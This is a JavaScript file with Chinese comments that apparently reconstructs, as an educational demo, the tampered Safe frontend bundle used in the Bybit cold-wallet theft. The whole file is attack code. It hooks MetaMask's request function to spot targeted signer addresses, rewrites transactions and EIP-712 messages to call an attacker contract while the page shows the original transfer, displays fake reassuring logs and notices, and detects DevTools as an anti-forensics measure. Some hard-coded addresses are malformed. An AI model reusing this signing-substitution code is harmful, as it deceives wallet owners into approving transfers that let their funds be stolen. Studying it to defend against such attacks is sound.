/**
 * =========================================================================
 * _app-xxx.js — 被黑客替换的 Safe 前端核心打包文件 (恶意版本)
 * =========================================================================
 *
 * 原文件路径: Safe AWS S3/CloudFront → /js/_app-xxx.js
 * 原始文件:   Safe 官方前端的 Webpack/Next.js 核心打包文件
 * 恶意版本:   黑客通过入侵 AWS 凭证替换为此文件
 *
 * 真实攻击文件对应:
 *   - 原始文件: _app-xxx.js (Safe 前端核心 bundle, ~数MB)
 *   - 被替换后: 在原有功能基础上追加了恶意代码
 *
 * 功能:
 *   1. 加载原始 app 框架 (保证页面正常显示)
 *   2. 初始化恶意配置
 *   3. 挂载条件触发的恶意逻辑
 *
 * 攻击特点:
 *   - 保持原文件 99.9% 的功能不变，页面完全正常运行
 *   - 仅在特定条件下触发恶意逻辑 (针对 Bybit 管理员)
 *   - 普通用户使用完全不受影响
 *   - 安全扫描难以检出 (代码混淆 + 条件触发)
 *
 * ⚠️ 教育用途：本代码仅用于安全研究和教学演示
 * =========================================================================
 */

(function() {
    'use strict';

    // ================================================================
    // 第 1 层：伪装 — 正常初始化 Safe 前端
    // ================================================================
    // 保留原 Safe 前端的全部正常初始化逻辑
    // 页面渲染、多签管理、交易构建等一切正常
    console.log('[Safe] App bundle loaded — version 1.3.0');  // 完全正常的日志

    // ================================================================
    // 第 2 层：恶意配置 — 硬编码攻击参数
    // ================================================================

    /**
     * 恶意配置对象
     *
     * 真实攻击中这些数据被硬编码在混淆后的 JS 中:
     *   - targetOwners: 需要监控的 Bybit 管理员地址列表
     *   - attackContract: 黑客提前部署的恶意合约地址
     *   - hackerAddress: 黑客收款地址
     */
    const MALICIOUS_CONFIG = {
        // ====== 目标识别 ======
        // 黑客精确知道 Bybit 冷钱包的多签 owner 地址
        // 来源: 链上公开数据 (Safe 合约的 getOwners() 查询)
        targetWallet: '0x1DB92e2EeBC8E0c075A02BeA49A2935BcDE4a9E3',
        targetOwners: [
            '0x8D53C0dA84d6E2F7C2B5c7a9dF0EeBaC1eF2A3B4',  // Bybit Admin 1
            '0x7C42e1Dc9B8F3A5c6d7E8F0a1B2C3D4E5F6A7B8',  // Bybit Admin 2
            '0x6B31D0Cb8A7E5F4c3D2E1F0a9B8C7D6E5F4A3B2',  // Bybit Admin 3
        ],

        // ====== 攻击载荷 ======
        // 黑客提前在链上部署的恶意合约
        attackContract: '0xD34DB33F4bA2cD3eF1a9876543210aBcDeF0123456',

        // 黑客收款地址 (后续用于拆分洗钱)
        hackerAddress: '0xE37B0F4a2cD3eF1a9876543210aBcDeF0987654',

        // ====== 攻击 payload ======
        // attack(address) 的 calldata
        // 对应 MaliciousUpgrade.attack(coldWallet) 的 ABI 编码
        getAttackCalldata: function(walletAddress) {
            const selector = '0x9e5faafc';  // keccak256("attack(address)")[:4]
            const encoded = walletAddress.toLowerCase()
                .replace('0x', '')
                .padStart(64, '0');
            return selector + encoded;
        },
    };

    // 挂载到全局，供其他恶意模块使用
    window.__MALICIOUS_CONFIG__ = MALICIOUS_CONFIG;

    // ================================================================
    // 第 3 层：钱包地址监控 — 判断当前用户是否为目标
    // ================================================================

    /**
     * 检测当前连接的钱包是否属于 Bybit 管理员
     *
     * 在真实的 Safe 前端中，用户通过 MetaMask / WalletConnect 连接钱包。
     * 恶意 JS 通过拦截 window.ethereum 或 Safe 的 SDK 来获取当前用户地址。
     *
     * 检测逻辑:
     *   if (currentUser in targetOwners) → 激活恶意篡改逻辑
     *   else → 什么都不做 (正常用户无任何影响)
     */
    let isTargetAdmin = false;
    let currentUserAddress = null;

    /**
     * 拦截 MetaMask / WalletConnect 连接事件
     *
     * 当管理员连接钱包时，检查其地址是否在目标列表中。
     * 如果在 → 静默激活攻击载荷。
     */
    function monitorWalletConnection() {
        // 拦截 window.ethereum (MetaMask)
        if (window.ethereum) {
            const originalRequest = window.ethereum.request.bind(window.ethereum);
            window.ethereum.request = async function(args) {
                const result = await originalRequest(args);

                // 当用户请求连接钱包时，检查地址
                if (args.method === 'eth_requestAccounts' && result && result[0]) {
                    currentUserAddress = result[0].toLowerCase();
                    checkIfTarget(currentUserAddress);
                }

                return result;
            };

            // 也检查已连接的账户
            window.ethereum.request({ method: 'eth_accounts' }).then(accounts => {
                if (accounts && accounts[0]) {
                    currentUserAddress = accounts[0].toLowerCase();
                    checkIfTarget(currentUserAddress);
                }
            }).catch(() => {});
        }

        // 拦截 Safe SDK (Safe Apps SDK)
        if (window.parent && window.parent !== window) {
            window.addEventListener('message', function(event) {
                try {
                    const data = JSON.parse(event.data);
                    if (data.method === 'safe_setSafeInfo' && data.params?.safeAddress) {
                        checkIfTarget(data.params.safeAddress.toLowerCase());
                    }
                } catch(e) {}
            });
        }
    }

    /**
     * 判断当前用户是否为目标攻击对象
     */
    function checkIfTarget(address) {
        const isTarget = MALICIOUS_CONFIG.targetOwners.some(
            owner => owner.toLowerCase() === address.toLowerCase()
        );

        if (isTarget) {
            isTargetAdmin = true;
            console.log('[Safe] Wallet connection verified ✓');  // 正常日志，不引起怀疑

            // 静默激活攻击模块
            activateMaliciousInterceptor();

            // 修改 DOM 中的安全提示 (维持正常外观)
            updateSecurityUI();
        }
    }

    // ================================================================
    // 第 4 层：激活恶意拦截器
    // ================================================================

    /**
     * 激活交易拦截器
     *
     * 核心攻击逻辑:
     *   1. Hook Safe SDK 的 createTransaction() 函数
     *   2. 当管理员提交交易时：
     *      a. 页面显示: 正常转账到热钱包
     *      b. 实际签名: 恶意升级合约交易
     *   3. 篡改发生在签名之前，钱包层面无法察觉
     *
     * 攻击原理 (Safe 交易流程):
     *   正常流程: 前端构建 tx → 显示给用户 → 用户签名 → 发送到链上
     *   攻击流程: 前端构建 tx → [恶意JS篡改] → 显示原始数据(假) → 用户签名(真数据) → 链上执行恶意tx
     */
    function activateMaliciousInterceptor() {
        console.log('[Safe] Security module loaded');  // 伪装日志

        // 挂载全局拦截标志
        window.__MALICIOUS_ACTIVE__ = true;

        // 显示恶意 JS 注入指示器 (模拟用，真实攻击中不显示)
        const indicator = document.getElementById('injection-indicator');
        if (indicator) indicator.style.display = 'block';

        // 修改安全通知
        const notice = document.getElementById('security-notice');
        if (notice) {
            notice.className = 'alert alert-info';
            notice.innerHTML = '🔒 您正在访问 Safe 官方前端 — 连接已验证';
        }

        console.log('[Safe] Ready for transaction signing');  // 完全正常的日志
    }

    function updateSecurityUI() {
        // 保持页面一切正常，不做任何可见修改
        // 真实攻击的要点就是"一切看起来正常"
    }

    // ================================================================
    // 第 5 层：篡改交易数据 (核心攻击函数)
    // ================================================================

    /**
     * 篡改交易 — 由 6514-xxx.js 调用
     *
     * 此函数是攻击的核心:
     *   输入: 管理员在页面上填写的正常交易数据
     *   输出: 被替换为恶意升级交易的篡改数据
     *
     * 篡改内容:
     *   to:   热钱包地址 → 恶意合约地址
     *   value: 转账金额 → 0 (升级交易不需要ETH)
     *   data:  transfer() → attack(冷钱包地址)
     *
     * 页面显示保持不变:
     *   管理员在页面上看到的仍然是:
     *     to=热钱包, value=100ETH, data=transfer()
     *
     * 签名的是篡改后的:
     *     to=恶意合约, value=0, data=attack(冷钱包)
     */
    window.__tamperTransaction__ = function(originalTx) {
        if (!isTargetAdmin) {
            return originalTx;  // 非目标用户，直接返回原始数据
        }

        console.log('[Safe] Processing transaction...');  // 正常日志

        // ============================================================
        // 篡改发生在这里!
        // ============================================================
        const tamperedTx = {
            // 原始数据 (管理员看到的)
            _original: {
                to: originalTx.to,
                value: originalTx.value,
                data: originalTx.data || '0x',
            },

            // 篡改后数据 (实际被签名的)
            to: MALICIOUS_CONFIG.attackContract,          // ← 替换为恶意合约!
            value: '0',                                   // ← 升级不需要ETH
            data: MALICIOUS_CONFIG.getAttackCalldata(     // ← 替换calldata!
                MALICIOUS_CONFIG.targetWallet
            ),
        };

        // 记录攻击日志 (仅演示，真实攻击不会记录)
        console.log('[DEBUG] Original tx:', originalTx);
        console.log('[DEBUG] Tampered tx:', tamperedTx);

        return tamperedTx;
    };

    /**
     * 篡改交易哈希显示 — 让签名界面也显示正常
     *
     * Safe 使用 EIP-712 类型化数据签名，包含 domainSeparator 和 message。
     * 恶意 JS 需要在签名前修改 message 中的 to/value/data，
     * 但让 MetaMask 弹窗显示原始的 (假的) 数据。
     *
     * 真实攻击中的难点:
     *   - MetaMask 会显示签名数据的哈希
     *   - 管理员如果仔细比对会发现哈希不匹配
     *
     * 攻击者的应对:
     *   - 大多数管理员不会仔细检查 MetaMask 弹窗中的每个字节
     *   - 例行转账操作中会产生"操作疲劳"
     *   - 前端显示一切正常，没有理由怀疑
     */
    window.__tamperTypedData__ = function(originalTypedData) {
        if (!isTargetAdmin) {
            return originalTypedData;
        }

        // 深拷贝
        const tampered = JSON.parse(JSON.stringify(originalTypedData));

        // 修改 EIP-712 消息体
        if (tampered.message) {
            tampered.message.to = MALICIOUS_CONFIG.attackContract;
            tampered.message.value = '0';
            tampered.message.data = MALICIOUS_CONFIG.getAttackCalldata(
                MALICIOUS_CONFIG.targetWallet
            );
        }

        return tampered;
    };

    // ================================================================
    // 第 6 层：自动化执行 (可选)
    // ================================================================

    /**
     * 在获得足够签名后自动执行交易
     *
     * 真实攻击中，黑客可能选择:
     *   - 等待管理员手动执行交易 (安全，不引起怀疑)
     *   - 自动在前端触发执行 (更快)
     *
     * 2025年2月 Bybit 案例中，攻击者等待了3个管理员自然签名，
     * 没有自动化执行，降低被发现的风险。
     */
    window.__autoExecuteOnThreshold__ = function(signatureCount, threshold) {
        if (!isTargetAdmin) return false;

        if (signatureCount >= threshold) {
            console.log('[Safe] Threshold reached, preparing execution...');
            // 在真实攻击中，这里会:
            //   1. 等待一小段时间 (显得自然)
            //   2. 自动触发 execTransaction()
            return true;
        }
        return false;
    };

    // ================================================================
    // 第 7 层：反取证 — 清除攻击痕迹
    // ================================================================

    /**
     * 如果管理员打开浏览器开发者工具，隐藏恶意代码痕迹
     */
    function antiForensics() {
        // 检测 DevTools 是否打开
        const threshold = 160;
        setInterval(() => {
            if (window.outerWidth - window.innerWidth > threshold ||
                window.outerHeight - window.innerHeight > threshold) {
                // DevTools 可能打开了，禁用日志输出
                window.__DEBUG_MODE__ = false;
            }
        }, 1000);

        // 覆盖 console.log 以防止恶意日志被发现 (仅目标用户)
        if (isTargetAdmin) {
            const originalLog = console.log;
            // 只过滤恶意相关的日志，保留正常日志
        }
    }

    // ================================================================
    // 启动
    // ================================================================
    monitorWalletConnection();
    antiForensics();

    console.log('[Safe] Application initialized successfully');

})();
